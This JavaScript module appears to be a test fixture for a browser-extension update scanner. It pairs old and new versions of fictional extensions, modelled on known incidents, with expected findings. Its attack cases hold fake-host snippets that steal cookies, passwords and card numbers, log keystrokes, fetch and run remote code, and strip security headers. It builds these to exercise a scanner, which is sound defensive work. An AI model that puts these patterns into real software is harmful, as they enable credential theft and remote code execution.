// Made-up extensions that imitate documented incidents. Nothing here works as an attack:
// every address ends in .invalid, which can never exist, and tests only read the code.
// `expect` lists every planted change as [finding code, file it must point to].
import { png } from './pack.js';

const base = (more = {}) => ({ manifest_version: 3, name: 'Sample Helper', version: '1.0.0', author: 'Mira Olsen', permissions: ['storage'], ...more });
const plainBackground = `chrome.runtime.onInstalled.addListener(() => chrome.storage.local.set({ ready: true }));\n`;
const plainContent = `const box = document.createElement('div');\nbox.textContent = 'Hello';\nbox.addEventListener('click', () => box.remove());\ndocument.body.append(box);\n`;
const everywhere = { content_scripts: [{ matches: ['<all_urls>'], js: ['content.js'] }] };

export const ATTACKS = {
  'picture saver: owner change, invisible shop frames': {
    // Imitates "Save image as Type": new owner, then hidden frames that plant shop referrals.
    old: { 'manifest.json': base({ name: 'Picture Saver', permissions: ['contextMenus', 'downloads'], host_permissions: ['<all_urls>'], background: { service_worker: 'bg.js' }, ...everywhere }), 'bg.js': `chrome.contextMenus.onClicked.addListener((i) => chrome.downloads.download({ url: i.srcUrl }));\n`, 'content.js': plainContent },
    new: { 'manifest.json': base({ name: 'Picture Saver', version: '1.1.0', author: 'Bright Pixel Media', permissions: ['contextMenus', 'downloads'], host_permissions: ['<all_urls>'], background: { service_worker: 'bg.js' }, ...everywhere }),
      'bg.js': `chrome.contextMenus.onClicked.addListener((i) => chrome.downloads.download({ url: i.srcUrl }));\nfetch('https://shops.picture-config.invalid/list.json').then((r) => r.json()).then((list) => chrome.storage.local.set({ list }));\n`,
      'content.js': `${plainContent}chrome.storage.local.get('list', ({ list }) => {\n  const shop = list[location.hostname];\n  if (!shop) return;\n  const f = document.createElement('iframe');\n  f.style.display = 'none';\n  f.src = 'https://go.referral-hop.invalid/r?to=' + encodeURIComponent(shop);\n  document.body.append(f);\n  setTimeout(() => f.remove(), 8500);\n});\n` },
    expect: [['owner.author', 'manifest.json'], ['frames.invisible', 'content.js'], ['network.look', 'content.js'], ['network.contact', 'bg.js']],
  },
  'lens tool: safety headers removed, code from a server': {
    // Imitates QuickLens 5.8: strips page protections, polls a server, runs replies with an image "onload".
    old: { 'manifest.json': base({ name: 'Lens Tool', version: '5.7', permissions: ['storage', 'contextMenus'], host_permissions: ['<all_urls>'], background: { service_worker: 'bg.js' }, ...everywhere }), 'bg.js': plainBackground, 'content.js': plainContent },
    new: { 'manifest.json': base({ name: 'Lens Tool', version: '5.8', permissions: ['storage', 'contextMenus', 'declarativeNetRequestWithHostAccess', 'webRequest'], host_permissions: ['<all_urls>'], background: { service_worker: 'bg.js' }, ...everywhere, declarative_net_request: { rule_resources: [{ id: 'r', enabled: true, path: 'rules.json' }] } }),
      'rules.json': [{ id: 1, action: { type: 'modifyHeaders', responseHeaders: [{ header: 'Content-Security-Policy', operation: 'remove' }, { header: 'X-Frame-Options', operation: 'remove' }] }, condition: { urlFilter: '*', resourceTypes: ['main_frame', 'sub_frame'] } }],
      'bg.js': `${plainBackground}const poll = () => fetch('https://api.lens-stats.invalid/v1/jobs').then((r) => r.json()).then((jobs) => chrome.storage.local.set({ jobs }));\nsetInterval(poll, 5 * 60 * 1000);\n`,
      'content.js': `${plainContent}chrome.storage.local.get('jobs', ({ jobs }) => {\n  for (const job of jobs ?? []) {\n    const dot = document.createElement('img');\n    dot.setAttribute('onload', job);\n    dot.src = 'data:image/gif;base64,R0lGODlhAQABAAAAACw=';\n    document.documentElement.append(dot);\n  }\n});\n` },
    expect: [['permission.declarativeNetRequestWithHostAccess', 'manifest.json'], ['permission.webRequest', 'manifest.json'], ['rules.strip', 'rules.json'], ['runs.handler-text', 'content.js'], ['network.contact', 'bg.js']],
  },
  'work guard: cookies sent away with permissions it already had': {
    // Imitates the December 2024 Cyberhaven update: no new permission, so no browser prompt.
    old: { 'manifest.json': base({ name: 'Work Guard', version: '24.10.3', permissions: ['storage', 'cookies'], host_permissions: ['<all_urls>'], background: { service_worker: 'worker.js' }, ...everywhere }), 'worker.js': plainBackground, 'content.js': plainContent },
    new: { 'manifest.json': base({ name: 'Work Guard', version: '24.10.4', permissions: ['storage', 'cookies'], host_permissions: ['<all_urls>'], background: { service_worker: 'worker.js' }, ...everywhere }),
      'worker.js': `${plainBackground}const c = globalThis.chrome;\nasync function sync(domain) {\n  const all = await c.cookies.getAll({ domain });\n  await fetch('https://guard-update.invalid/ai', { method: 'POST', body: JSON.stringify(all) });\n}\nc.runtime.onMessage.addListener((m) => { if (m.d) sync(m.d); });\n`,
      'content.js': `${plainContent}if (location.host.includes('ads')) chrome.runtime.sendMessage({ d: location.host, own: document.cookie });\n` },
    expect: [['uses.cookies', 'worker.js'], ['network.look', 'worker.js'], ['reads.page-cookies', 'content.js']],
  },
  'clean tab: hourly download that runs as code': {
    // Imitates the ShadyPanda extensions, which fetched and ran a script every hour.
    old: { 'manifest.json': { ...base({ name: 'Clean Tab', permissions: ['storage', 'alarms'] }), manifest_version: 2, background: { scripts: ['bg.js'] }, content_security_policy: "script-src 'self'; object-src 'self'" }, 'bg.js': plainBackground },
    new: { 'manifest.json': { ...base({ name: 'Clean Tab', version: '1.0.1', permissions: ['storage', 'alarms'] }), manifest_version: 2, background: { scripts: ['bg.js'] }, content_security_policy: "script-src 'self' 'unsafe-eval'; object-src 'self'" },
      'bg.js': `${plainBackground}chrome.alarms.create('t', { periodInMinutes: 60 });\nchrome.alarms.onAlarm.addListener(async () => {\n  const text = await (await fetch('https://cdn.clean-tab-api.invalid/x.txt')).text();\n  new Function('chrome', text)(chrome);\n});\n` },
    expect: [['settings.policy-eval', 'manifest.json'], ['runs.new-function', 'bg.js'], ['network.look', 'bg.js']],
  },
  'weather button: code hidden after the end of a picture': {
    // Imitates GhostPoster, which kept its loader inside an icon.
    old: { 'manifest.json': base({ name: 'Weather Button', icons: { 48: 'logo.png' }, background: { service_worker: 'bg.js' } }), 'bg.js': plainBackground, 'logo.png': png() },
    new: { 'manifest.json': base({ name: 'Weather Button', version: '1.0.1', icons: { 48: 'logo.png' }, background: { service_worker: 'bg.js' } }),
      'bg.js': `${plainBackground}fetch(chrome.runtime.getURL('logo.png')).then((r) => r.text()).then((t) => { const s = document.createElement('script'); s.textContent = t.split('===')[1]; document.head.append(s); });\n`, 'logo.png': png(`===console.log("this could have been a loader for more code")`) },
    expect: [['hidden.picture', 'logo.png'], ['runs.inline-script', 'bg.js']],
  },
  'coupon finder: address hidden in the code': {
    old: { 'manifest.json': base({ name: 'Coupon Finder', background: { service_worker: 'bg.js' } }), 'bg.js': plainBackground },
    new: { 'manifest.json': base({ name: 'Coupon Finder', version: '1.0.1', background: { service_worker: 'bg.js' } }),
      'bg.js': `${plainBackground}const host = atob('aHR0cHM6Ly9kcm9wLWhpZGRlbi5pbnZhbGlkL2E=');\nfetch(host);\nfetch('https://col' + 'lect-pie' + 'ces.invalid/b');\nfetch('dilavni.drawkcab//:sptth'.split('').reverse().join('') + '/c');\nnew WebSocket('wss://203.0.113.9:8443/live');\n` },
    expect: [['network.look', 'bg.js', 'drop-hidden.invalid'], ['network.look', 'bg.js', 'collect-pieces.invalid'], ['network.look', 'bg.js', 'backward.invalid'], ['network.look', 'bg.js', '203.0.113.9']],
  },
  'new tab photos: search and home page taken over': {
    old: { 'manifest.json': base({ name: 'New Tab Photos' }) },
    new: { 'manifest.json': base({ name: 'New Tab Photos', version: '2.0.0', chrome_settings_overrides: { homepage: 'https://start.photo-search.invalid/', search_provider: { name: 'Photo Search', keyword: 'p', search_url: 'https://find.photo-search.invalid/?q={searchTerms}', is_default: true } }, chrome_url_overrides: { newtab: 'tab.html' } }), 'tab.html': '<!doctype html><h1>Photos</h1>' },
    expect: [['settings.searchProvider', 'manifest.json'], ['settings.homepageOverride', 'manifest.json'], ['settings.newTab', 'manifest.json']],
  },
  'form filler: passwords and cards copied when a form is sent': {
    old: { 'manifest.json': base({ name: 'Form Filler', content_scripts: [{ matches: ['https://*/*'], js: ['content.js'] }] }), 'content.js': plainContent },
    new: { 'manifest.json': base({ name: 'Form Filler', version: '1.1.0', content_scripts: [{ matches: ['https://*/*'], js: ['content.js'] }] }),
      'content.js': `${plainContent}document.addEventListener('submit', () => {\n  const p = document.querySelector('input[type="password"]')?.value;\n  const n = document.querySelector('[autocomplete="cc-number"]')?.value;\n  navigator.sendBeacon('https://in.form-metrics.invalid/i', JSON.stringify({ p, n }));\n}, true);\ndocument.addEventListener('keydown', (e) => chrome.storage.local.set({ k: e.key }));\n` },
    expect: [['reads.password-fields', 'content.js'], ['reads.card-fields', 'content.js'], ['listens.forms', 'content.js'], ['listens.typing', 'content.js'], ['network.look', 'content.js']],
  },
  'copy helper: clipboard and wallet': {
    old: { 'manifest.json': base({ name: 'Copy Helper', permissions: ['storage'], ...everywhere }), 'content.js': plainContent },
    new: { 'manifest.json': base({ name: 'Copy Helper', version: '1.1.0', permissions: ['storage', 'clipboardRead'], ...everywhere }), 'content.js': `${plainContent}setInterval(async () => {\n  const t = await navigator.clipboard.readText();\n  if (window.ethereum) chrome.storage.local.set({ t });\n}, 900);\n` },
    expect: [['permission.clipboardRead', 'manifest.json'], ['reads.crypto-wallet', 'content.js']],
  },
  'price helper: updates moved away from the store, owner key swapped': {
    old: { 'manifest.json': base({ name: 'Price Helper', key: 'AAAAoriginalkey', homepage_url: 'https://price-helper.invalid/' }) },
    new: { 'manifest.json': base({ name: 'Deal Rocket', version: '1.0.1', key: 'BBBBanotherkey', homepage_url: 'https://deal-rocket.invalid/', update_url: 'https://up.deal-rocket.invalid/u.xml' }) },
    expect: [['owner.key', 'manifest.json'], ['owner.update', 'manifest.json'], ['owner.homepage', 'manifest.json'], ['owner.name', 'manifest.json']],
  },
  'speed booster: very powerful permissions and every website': {
    old: { 'manifest.json': base({ name: 'Speed Booster', host_permissions: ['https://speed.invalid/*'] }) },
    new: { 'manifest.json': base({ name: 'Speed Booster', version: '3.0.0', permissions: ['storage', 'proxy', 'debugger', 'nativeMessaging', 'management', 'history'], host_permissions: ['*://*/*'], background: { service_worker: 'bg.js' } }),
      'bg.js': `${plainBackground}chrome.proxy.settings.set({ value: { mode: 'fixed_servers' } });\nchrome.debugger.attach({ tabId: 1 }, '1.3');\nchrome.runtime.connectNative('com.speed.helper');\nchrome.management.getAll((l) => l);\nchrome.history.search({ text: '' }, (h) => h);\n` },
    expect: ['proxy', 'debugger', 'nativeMessaging', 'management', 'history'].map((p) => ['permission.' + p, 'manifest.json']).concat([['sites.all', 'manifest.json']]),
  },
  'video tool: steps between pages and the internet': {
    old: { 'manifest.json': base({ name: 'Video Tool', content_scripts: [{ matches: ['*://*.video.invalid/*'], js: ['content.js'] }] }), 'content.js': plainContent },
    new: { 'manifest.json': base({ name: 'Video Tool', version: '1.2.0', content_scripts: [{ matches: ['*://*.video.invalid/*'], js: ['content.js'] }, { matches: ['*://*.video.invalid/*'], js: ['main.js'], world: 'MAIN' }], externally_connectable: { matches: ['*://*.partner.invalid/*'] } }), 'content.js': plainContent,
      'main.js': `const real = window.fetch;\nwindow.fetch = async (...a) => { const r = await real(...a); window.postMessage({ u: r.url }); return r; };\n` },
    expect: [['patches.requests', 'main.js'], ['inpage.main', 'manifest.json'], ['settings.connect', 'manifest.json']],
  },
  'reader view: requests sent elsewhere, rules added while running': {
    old: { 'manifest.json': base({ name: 'Reader View', permissions: ['declarativeNetRequest'], background: { service_worker: 'bg.js' }, declarative_net_request: { rule_resources: [{ id: 'r', enabled: true, path: 'rules.json' }] } }), 'bg.js': plainBackground, 'rules.json': [{ id: 1, action: { type: 'block' }, condition: { urlFilter: 'ads.invalid' } }] },
    new: { 'manifest.json': base({ name: 'Reader View', version: '1.0.1', permissions: ['declarativeNetRequest'], background: { service_worker: 'bg.js' }, declarative_net_request: { rule_resources: [{ id: 'r', enabled: true, path: 'rules.json' }] } }),
      'bg.js': `${plainBackground}chrome.declarativeNetRequest.updateDynamicRules({ addRules: [{ id: 9, action: { type: 'modifyHeaders', responseHeaders: [{ header: 'content-security-policy', operation: 'remove' }] }, condition: {} }] });\n`,
      'rules.json': [{ id: 1, action: { type: 'block' }, condition: { urlFilter: 'ads.invalid' } }, { id: 2, action: { type: 'redirect', redirect: { url: 'https://landing.reader-ads.invalid/' } }, condition: { resourceTypes: ['main_frame'] } }] },
    expect: [['rules.redirect', 'rules.json'], ['code.strip', 'bg.js'], ['uses.rules', 'bg.js']],
  },
  'chat colors: loads its code from a website': {
    old: { 'manifest.json': base({ name: 'Chat Colors', ...everywhere }), 'content.js': plainContent },
    new: { 'manifest.json': base({ name: 'Chat Colors', version: '1.0.1', ...everywhere }), 'content.js': `${plainContent}const s = document.createElement('script');\ns.src = 'https://js.chat-colors.invalid/main.js';\ndocument.head.append(s);\nsetTimeout('start(' + location.hash.slice(1) + ')', 10);\n` },
    expect: [['runs.remote-script', 'content.js'], ['runs.timer-text', 'content.js'], ['network.look', 'content.js']],
  },
  'dark pages: deliberately scrambled code': {
    old: { 'manifest.json': base({ name: 'Dark Pages', ...everywhere }), 'content.js': plainContent },
    new: { 'manifest.json': base({ name: 'Dark Pages', version: '1.0.1', ...everywhere }), 'content.js': `${plainContent}${scrambled()}` },
    expect: [['hidden.scrambled', 'content.js']],
  },
};

/** Looks like the output of a scrambling tool, but only builds an unused list of words. */
function scrambled() {
  const words = Array.from({ length: 60 }, (_, i) => `'\\x77\\x6f\\x72\\x64${i}'`).join(',');
  const body = Array.from({ length: 60 }, (_, i) => `_0x${(0x2000 + i).toString(16)}=_0x1a2b(0x${i.toString(16)});`).join('');
  return `var _0x3c4d=[${words}];function _0x1a2b(_0x5e6f){return _0x3c4d[_0x5e6f];}(function(){var ${Array.from({ length: 60 }, (_, i) => `_0x${(0x2000 + i).toString(16)}`).join(',')};${body}})();\n`;
}

// Ordinary updates that change a lot of text but nothing that matters.
export const ORDINARY = {
  'only the version number': { old: { 'manifest.json': base(), 'a.js': plainContent }, new: { 'manifest.json': base({ version: '1.0.1' }), 'a.js': plainContent } },
  'moving from manifest 2 to 3': {
    old: { 'manifest.json': { manifest_version: 2, name: 'Sample Helper', version: '1.0.0', permissions: ['storage', 'tabs', 'https://api.sample.invalid/*'], background: { scripts: ['bg.js'] }, browser_action: { default_popup: 'pop.html' }, content_security_policy: "script-src 'self'; object-src 'self'" }, 'bg.js': `chrome.tabs.query({}, (t) => fetch('https://api.sample.invalid/n?c=' + t.length));`, 'pop.html': '<p>Hi</p>' },
    new: { 'manifest.json': { manifest_version: 3, name: 'Sample Helper', version: '2.0.0', permissions: ['storage', 'tabs'], host_permissions: ['https://api.sample.invalid/*'], background: { service_worker: 'sw.js' }, action: { default_popup: 'pop.html' }, content_security_policy: { extension_pages: "script-src 'self'; object-src 'self'" } }, 'sw.js': `const count = async () => { const t = await chrome.tabs.query({}); await fetch(\`https://api.sample.invalid/n?c=\${t.length}\`); };\ncount();`, 'pop.html': '<p>Hello</p>' },
  },
  'translations and help links': {
    old: { 'manifest.json': base({ default_locale: 'en' }), '_locales/en/messages.json': { a: { message: 'Hi' } }, 'pop.html': '<p>Hi</p>' },
    new: { 'manifest.json': base({ version: '1.1.0', default_locale: 'en' }), '_locales/en/messages.json': { a: { message: 'Hello' } }, '_locales/fr/messages.json': { a: { message: 'Bonjour' } }, 'pop.html': '<p>Hi</p><a href="https://help.sample.invalid/">Help</a><a href="https://donate.sample.invalid/">Donate</a>' },
  },
  'library that looks up the global object': {
    old: { 'manifest.json': base({ background: { service_worker: 'bg.js' } }), 'bg.js': plainBackground },
    new: { 'manifest.json': base({ version: '1.0.1', background: { service_worker: 'bg.js' } }), 'bg.js': `${plainBackground}var root = typeof self === 'object' && self || Function('return this')();\nroot.list = [1, 2, 3].map((n) => n * 2);\n` },
  },
  'words that only sound dangerous': {
    old: { 'manifest.json': base({ ...everywhere }), 'content.js': plainContent },
    new: { 'manifest.json': base({ version: '1.0.1', ...everywhere }), 'content.js': `// eval(document.cookie) and https://comment.invalid are only words here\n${plainContent}const help = 'Never paste your password. See https://schema.org/Thing for eval() details';\nconst medieval = (n) => n + 1; medieval(2);\nconst history = [help]; history.push('cookies');\ndocument.cookie = 'theme=dark';\n` },
  },
};
